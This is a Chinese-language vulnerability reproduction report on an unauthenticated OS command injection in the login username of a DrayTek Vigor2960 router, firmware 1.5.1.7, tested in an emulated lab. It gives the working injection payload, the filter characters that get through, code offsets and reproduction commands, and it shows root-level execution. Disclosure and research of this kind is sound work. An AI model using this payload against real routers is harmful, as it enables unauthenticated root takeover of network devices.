# VULN-login-2fa-username-cmdinj —— DrayTek Vigor2960 1.5.1.7 未认证的 LDAP/SSLTunnel 登录用户名进入 2FA 检查命令（0x18a9c）的 OS 命令注入（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229，`/etc/version` = `Vigor2960 / 1.5.1.7_Beta / 1.0`），本地仿真镜像 `draytek-vigor2960:1.5.1.7`，镜像 digest `sha256:51d67688c797f6f52c7ec9f2330d9426c5dc80d5236f91e5e725e1699b0925c9`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `action=login`（handler 0x2ba84）。`formusername` base64 解码后经 0xac80 / 0xaeb4 过滤（替换 `; % \` | > 引号 $ TAB LF CR`，**放行 `&`、`<`、`/`、`#` 和空格**）；当 `ssltunnel_config.ssltunnel.user_auth` 含 `ldap` 且请求走 HTTPS（`getenv("HTTPS")=="on"`）时，认证助手 0x2b70c 调 0x2b104 做 LDAP 绑定，成功后以角色 `sslvpnuser` 接受登录，成功路径 0x2c0e0 → 0x2c0fc 调 0x18a9c，把**请求里的原始用户名**未加引号地拼进两条 shell 命令（run_command / popen）
- 触发机理：0x18a9c 的模板 `/sbin/auth_check.sh Interface %s %s`（0x18b20，用户名 + HTTP_HOST）与 `uci get %s.%s.login_%s`（0x18bcc）。用户名 `x&/bin/sh</tmp/w5_2fa #` 让第一条命令变成 `/sbin/auth_check.sh Interface x&/bin/sh</tmp/w5_2fa # <host>`：`&` 另起一条命令、`#` 注释掉尾部 host，`/bin/sh` 于是以 root 执行容器内脚本 `/tmp/w5_2fa`
- 可观察现象（对照 → 触发）：
  - 上下文：HTTPS + 良性用户名 `w5ldapuser` → HTTP 200 `sslvpnuser`（说明走的是 HTTPS 的 LDAP 分支）
  - 对照：HTTPS + 用户名 `x/bin/sh</tmp/w5_2fa`（去掉 `&`）→ HTTP 200 `sslvpnuser`，无 marker
  - 对照 2：同样的 payload 走明文 HTTP → HTTP 200 `nil`（没有 LDAP 分支），无 marker
  - 触发：HTTPS + 用户名 `x&/bin/sh</tmp/w5_2fa #` → HTTP 200 `sslvpnuser`，`/tmp/w5_2fa_pwn` = `W5_2FA_MARKER` + `uid=0(root) gid=0(root)`
- 证据（本目录）：
  - `evidence/VULN-login-2fa-username-cmdinj.pcap` —— 59 帧真实 dumpcap 抓包（sha256 `5cad5f590f44183e6b553cd238f96de636db503d57cc20f8e12f28c757beb4bc`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-login-2fa-username-cmdinj.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`（耗时 20s，nonce `RV-f5e8d6d15021bdf9adcb6306`）

## 2. 前置条件与边界

- **未认证**（`action=login`），但依赖管理员侧已配置 LDAP 式 SSL VPN 认证：`ssltunnel_config.ssltunnel.user_auth` 含 `ldap`、`ldap_profile` 指向一个启用的 `ldap.<profile>`，且该 LDAP 服务器接受任意绑定。实验室在容器内起了一个最小 LDAP 应答器（仅绑容器内 `127.0.0.1:389`）
- 必须走 **HTTPS**（443；本次宿主映射 18126→443）：明文 HTTP 分支不进入 LDAP 认证路径，返回 `nil`
- 实验环境预置（由 PoC 通过 `docker exec` 幂等准备，非攻击面）：LDAP mock 进程与脚本 `/tmp/w5_ldapmock.py`、uci 配置（`ldap.profile` 启用 + `ssltunnel_config.ssltunnel.user_auth=ldap`、`ldap_profile=profile`）、辅助脚本 `/fw/tmp/w5_2fa`、每 IP 登录失败计数 `/fw/tmp/login_ip` 重置为 `{}`（阈值 `acc_ctrl.access_control.fail_times` 出厂为 2，失败计数到阈值后登录要过 captcha 门）
- 目标 HTTPS 证书为出厂自签（已过期），PoC 用 `ssl.CERT_NONE` 客户端直连，未替换容器证书
- 非侵入性：只执行 `echo` / `id` 写 marker；未做后续利用
- 只在 Docker + qemu-user 固件仿真验证，未上真机；未验证 WAN 侧暴露

## 3. 复现环境

- 固件：`Vigor2960_v1.5.1.7.zip` 内 `V2960_1517.all`；UBIFS rootfs 解包到镜像 `/fw`
- 架构：ARM 32-bit EABI4 LSB（glibc 2.7）；容器内 `qemu-arm-static` + `chroot /fw` 跑原厂 lighttpd（80 和 443 都监听，mod_cgi 调 `mainfunction.cgi`）
- 启动（本次验证实例）：`docker run -d --name vigor2960-rv5 -p 127.0.0.1:18125:80 -p 127.0.0.1:18126:443 draytek-vigor2960:1.5.1.7`
- 容器内 x86 自己的 `python3` 跑 LDAP mock（只监听容器内回环）；固件 user-space 在 `chroot /fw` 里

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 -p 127.0.0.1:18097:443 "$IMG"
until curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
      http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done
bash "$KIT/scripts/preflight.sh" --profile repro
VIGOR_CONTAINER=vigor2960-1517 bash "$KIT/scripts/repro-verify.sh" \
     "$PROJ/poc/vuln-login-2fa-username-cmdinj.py" --target https://127.0.0.1:18097 \
     --cve VULN-login-2fa-username-cmdinj --project "$PROJ" \
     --capture-port 18097 --update-manifest --timeout 180
docker rm -f vigor2960-1517
```

本次生成上述 PCAP 时实际用的容器是 `vigor2960-rv5`、宿主端口 **18126**→容器 443（抓包 filter `tcp port 18126`，见 `evidence/MAP.tsv`），明文 HTTP 对照走 18125（PoC 用 `--http-target` 或默认 `https 端口 - 1` 推导）。换端口时把 `--target` / `--http-target` / `--capture-port` 同步改掉即可。

PoC 用法：`REPRO_NONCE=RV-xxx python3 poc/vuln-login-2fa-username-cmdinj.py --target https://127.0.0.1:18097`
（`REPRO_NONCE` 由 `repro-verify.sh` 注入；请求为 TLS 加密，PoC 除在 HTTP 头加 `X-Repro-Nonce` 外，还把这个 nonce 作为 TLS SNI `server_hostname`（`<nonce>.localhost`），从而在抓包 ClientHello 明文里可检出 nonce）

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-login-2fa-username-cmdinj.pcap`，59 帧，19656 字节，sha256 `5cad5f590f44183e6b553cd238f96de636db503d57cc20f8e12f28c757beb4bc`
- 本次运行 nonce：`RV-f5e8d6d15021bdf9adcb6306`（见 `MANIFEST.json`；PCAP 原始字节里可检索到 3 次——三次 HTTPS 握手的 ClientHello SNI，见下）
- 登记时间（`MANIFEST.json` 的 `verified_at`，finalize 回填）：`2026-12-22T04:13:34Z`
- 抓包溯源（`evidence/MAP.tsv`）：iface=`any`，filter=`tcp port 18126`，started_at=`2026-12-22T04:00:18Z`，stopped_at=`2026-12-22T04:00:39Z`，tag=`rv-VULN-login-2fa-username-cmdinj-1797912018-2435856`；MAP.tsv 该行 nonce 列已按 MANIFEST.json 对齐为本次运行 nonce `RV-f5e8d6d15021bdf9adcb6306`
- 逐流摘要：3 条到 `127.0.0.1:18126` 的 TCP 会话（各一次 TLS 握手 + 一个 POST `/cgi-bin/mainfunction.cgi`）。HTTP 内容在 TLS 内不可见，故以握手/SNI 帧定位：

| 帧 | 内容 | 说明 |
|---|---|---|
| 1-21 | TCP + TLS + POST（SNI 在帧 4 = `RV-f5e8d6d15021bdf9adcb6306.localhost`） | 上下文：良性用户名 `w5ldapuser` |
| 22-40 | TCP + TLS + POST（SNI 在帧 25） | 对照：`x/bin/sh</tmp/w5_2fa`（无 `&`） |
| 41-59 | TCP + TLS + POST（SNI 在帧 44） | 触发：`x&/bin/sh</tmp/w5_2fa #` |
| （不在此 PCAP） | 明文 HTTP POST 到 18125（`tcp port 18126` 过滤器未覆盖） | 对照 2：同 payload 走 HTTP，返回 `nil`、无 marker |

复核：`tshark -r evidence/VULN-login-2fa-username-cmdinj.pcap -Y 'tls.handshake.extensions_server_name' -T fields -e frame.number -e tls.handshake.extensions_server_name`

### 5.2 关键响应 / 日志

- 上下文（HTTPS `w5ldapuser`）：HTTP 200 正文 `sslvpnuser`（LDAP 绑定成功后的角色串）
- 对照（HTTPS `x/bin/sh</tmp/w5_2fa`，无 `&`）：HTTP 200 正文 `sslvpnuser`，容器 `/tmp/w5_2fa_pwn` 不存在
- 对照 2（明文 HTTP 同 payload）：HTTP 200 正文 `nil`，无 marker
- 触发（HTTPS `x&/bin/sh</tmp/w5_2fa #`）：HTTP 200 正文 `sslvpnuser`，`docker exec vigor2960-rv5 cat /fw/tmp/w5_2fa_pwn` →
  ```
  W5_2FA_MARKER
  uid=0(root) gid=0(root)
  ```
- 归因：容器内 LDAP 应答器日志 `/tmp/w5_ldapmock.log` 记录了注入用户名的绑定/搜索：
  `search base='cn=x&/bin/sh</tmp/w5_2fa #,dc=test'`
  （而 lighttpd 日志里 0x2b104 那条 `json get ldap_user.%s_%s.group` 路径因用户名中的空格被改写而报 `sh: cannot open /tmp/w5_2fa_172-17-0-1.group: No such file`，说明 marker 只能来自 0x18a9c 的 `/sbin/auth_check.sh Interface %s %s` 命令）
- PoC 每次请求都带 `X-Repro-Nonce`（TLS 内），并以同一 nonce 作为 SNI，可在 PCAP 原始字节中检索到

## 6. 对照与判定标准

| 步骤 | 输入（`action=login`；无 Cookie） | 预期 | 实测 |
|---|---|---|---|
| 上下文 | HTTPS，`formusername` = base64(`w5ldapuser`) | 走 HTTPS 的 LDAP 分支 | 200 `sslvpnuser`，mock 日志有新绑定 |
| 对照 | HTTPS，base64(`x/bin/sh</tmp/w5_2fa`)（无 `&`） | 无第二命令，无 marker | 200 `sslvpnuser`，无 marker |
| 对照 2 | 明文 HTTP，base64(`x&/bin/sh</tmp/w5_2fa #`) | 无 LDAP 分支 | 200 `nil`，无 marker（该请求不在 18126 的 PCAP 里） |
| 触发 | HTTPS，base64(`x&/bin/sh</tmp/w5_2fa #`) | `&` 断句 + `#` 注释，`/bin/sh` 执行脚本 | 200 `sslvpnuser`，marker 含 `W5_2FA_MARKER` 与 `uid=0(root) gid=0(root)` |

## 7. 没测 / 未成功的部分（如实边界）

- 只在 Docker + qemu-user 固件仿真（`chroot /fw`）验证，未上真机；未验证 WAN 侧暴露
- 依赖实验预置的 LDAP 应答器与 uci 配置（见 §2）；未测真实 LDAP 服务器/多 profile 情况
- HTTPS 使 HTTP 请求内容在 PCAP 里不可见，nonce 通过 TLS SNI 明文绑定；对照 2 走 18125，不在本 PCAP 过滤范围内
- 未测 `group=operator` 等其它角色映射；未做持久化、提权后利用
- 未测 HTTP_HOST 注入（`Host` 头受 lighttpd 白名单 0x219f4 约束，hunt 阶段已排除）
- 与 `VULN-login-ldapcheck-second-entry`（同一登录入口的 0x2b104 sink）为不同 sink，本报告只覆盖 0x18a9c
- 本报告引用的 hunt 阶段证据（无 PCAP）在 `../draytek_vigor2960_1.5.1.7_hunt10/hunt/findings/VULN-login-2fa-username-cmdinj.md`，与本复现交付互相独立

## 8. 参考

- 本固件静态分析：`mainfunction.cgi` `login` 0x2ba84；认证助手 0x2b70c；过滤 0xac80 / 0xaeb4；base64 0xb180；`getenv("HTTPS")` 0x2b828；`0x2b8b8 bl 0x2b104`；登录成功 0x2c0e0 → 0x2c0fc；0x18a9c（0x18b20 `/sbin/auth_check.sh Interface %s %s`、0x18b38 run_command、0x18bcc `uci get %s.%s.login_%s`、0x18c1c run_command）
- CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')
- 相关：`VULN-ldap-search-dn-cmdinj`（本项目另一条 ldap 相关注入）
